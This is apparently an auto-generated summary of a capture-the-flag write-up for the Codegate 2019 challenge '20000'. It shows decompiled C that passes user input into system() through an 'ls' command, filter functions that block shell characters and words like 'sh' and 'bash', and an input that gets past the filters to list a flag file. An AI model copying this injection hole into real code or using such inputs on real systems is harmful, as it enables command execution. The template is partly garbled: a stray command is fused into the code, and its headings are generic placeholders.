# 20000

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A010DF105F2E38A4`
> Repository: perfectblue/ctf-writeups
> Original path: 2019/codegate-2019-quals/20000/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/codegate-2019-quals/20000/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2019
**Difficulty:** 

## Description

Public 2019 write-up for 20000.

## Concept

Reproduce the documented solution for 20000 and recover the flag.

## Objective

Reproduce the documented solution for 20000 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nc {target_ip} 15959

Download
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
./20000

   /$$$$$$   /$$$$$$   /$$$$$$   /$$$$$$   /$$$$$$
  /$$__  $$ /$$$_  $$ /$$$_  $$ /$$$_  $$ /$$$_  $$
 |__/  \ $$| $$$$\ $$| $$$$\ $$| $$$$\ $$| $$$$\ $$
   /$$$$$$/| $$ $$ $$| $$ $$ $$| $$ $$ $$| $$ $$ $$
  /$$____/ | $$\ $$$$| $$\ $$$$| $$\ $$$$| $$\ $$$$
 | $$      | $$ \ $$$| $$ \ $$$| $$ \ $$$| $$ \ $$$
 | $$$$$$$$|  $$$$$$/|  $$$$$$/|  $$$$$$/|  $$$$$$/
 |________/ \______/  \______/  \______/  \______/

INPUT : g
Error: ./20000_so/lib_0.so: cannot open shared object file: No such file or directory
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
$ LD_DEBUG=libs  ./20000
...
   /$$$$$$   /$$$$$$   /$$$$$$   /$$$$$$   /$$$$$$
  /$$__  $$ /$$$_  $$ /$$$_  $$ /$$$_  $$ /$$$_  $$
 |__/  \ $$| $$$$\ $$| $$$$\ $$| $$$$\ $$| $$$$\ $$
   /$$$$$$/| $$ $$ $$| $$ $$ $$| $$ $$ $$| $$ $$ $$
  /$$____/ | $$\ $$$$| $$\ $$$$| $$\ $$$$| $$\ $$$$
 | $$      | $$ \ $$$| $$ \ $$$| $$ \ $$$| $$ \ $$$
 | $$$$$$$$|  $$$$$$/|  $$$$$$/|  $$$$$$/|  $$$$$$/
 |________/ \______/  \______/  \______/  \______/

INPUT : 5
     28885:
     28885:     calling init: ./20000_so/lib_5.so
     28885:
     28885:
     28885:     calling init: ./20000_so/lib_5091.so
     28885:
     28885:
     28885:     calling init: ./20000_so/lib_17470.so
     28885:
This is lib_5 file.
How do you find vulnerable file?
a
ls: cannot access 'a'$'\n': No such file or directory
...

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
signed __int64 test()
{
  char *v0; // rax
  signed __int64 result; // rax
  char *v2; // rax
  void (__fastcall *v3)(char *, char *); // [rsp+0h] [rbp-B0h]
  void (__fastcall *v4)(char *); // [rsp+8h] [rbp-A8h]
  void *handle; // [rsp+10h] [rbp-A0h]
  void *v6; // [rsp+18h] [rbp-98h]
  char buf; // [rsp+20h] [rbp-90h]
  __int16 v8; // [rsp+50h] [rbp-60h]
  char s; // [rsp+60h] [rbp-50h]
  __int16 v10; // [rsp+90h] [rbp-20h]
  unsigned __int64 v11; // [rsp+98h] [rbp-18h]

  v11 = __readfsqword(0x28u);
  memset(&buf, 0, 0x30uLL);
  v8 = 0;
  memset(&s, 0, 0x30uLL);
  v10 = 0;
  handle = dlopen("./20000_so/lib_5091.so", 1);
  if ( handle )
  {
    v3 = (void (__fastcall *)(char *, char *))dlsym(handle, "filter1");
    v6 = dlopen("./20000_so/lib_17470.so", 1);
    if ( v6 )
    {
      v4 = (void (__fastcall *)(char *))dlsym(v6, "filter2");
      puts("This is lib_5 file.");
      puts("How do you find vulnerable file?");
      read(0, &buf, 0x32uLL);
      v3(&buf, &buf);
      v4(&buf);
      sprintf(&s, "ls \"%s\"", &buf);
      system(&s);
      dlclose(handle);
      dlclose(v6);
      result = 0LL;
    }ls "" . ""
    else
    {
      v2 = dlerror();
      fprintf(stderr, "Error: %s\n", v2);
      result = 0xFFFFFFFFLL;
    }
  }
  else
  {
    v0 = dlerror();
    fprintf(stderr, "Error: %s\n", v0);
    result = 0xFFFFFFFFLL;
  }
  return result;
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```c
char *__fastcall filter2(const char *a1)
{
  char *result; // rax

  if ( strchr(a1, 'v') )
    exit(0);
  if ( strchr(a1, 'm') )
    exit(0);
  if ( strchr(a1, 'p') )
    exit(0);
  if ( strchr(a1, 'd') )
    exit(0);
  if ( strchr(a1, 'n') )
    exit(0);
  if ( strstr(a1, "bin") )
    exit(0);
  if ( strstr(a1, "sh") )
    exit(0);
  if ( strstr(a1, "bash") )
    exit(0);
  if ( strchr(a1, 'f') )
    exit(0);
  if ( strchr(a1, 'l') )
    exit(0);
  result = strchr(a1, 'g');
  if ( result )
    exit(0);
  return result;
}
char *__fastcall filter1(const char *a1)
{
  char *result; // rax

  if ( strchr(a1, ';') )
    exit(0);
  if ( strchr(a1, '*') )
    exit(0);
  if ( strchr(a1, '|') )
    exit(0);
  if ( strchr(a1, '&') )
    exit(0);
  if ( strchr(a1, '$') )
    exit(0);
  if ( strchr(a1, '`') )
    exit(0);
  if ( strchr(a1, '>') )
    exit(0);
  if ( strchr(a1, '<') )
    exit(0);
  result = strchr(a1, 'r');
  if ( result )
    exit(0);
  return result;
}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
INPUT :5
This is lib_5 file.
How do you find vulnerable file?
".
20000
20000_so
20000_so.tar.gz
flag

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2019/codegate-2019-quals/20000/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/codegate-2019-quals/20000/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
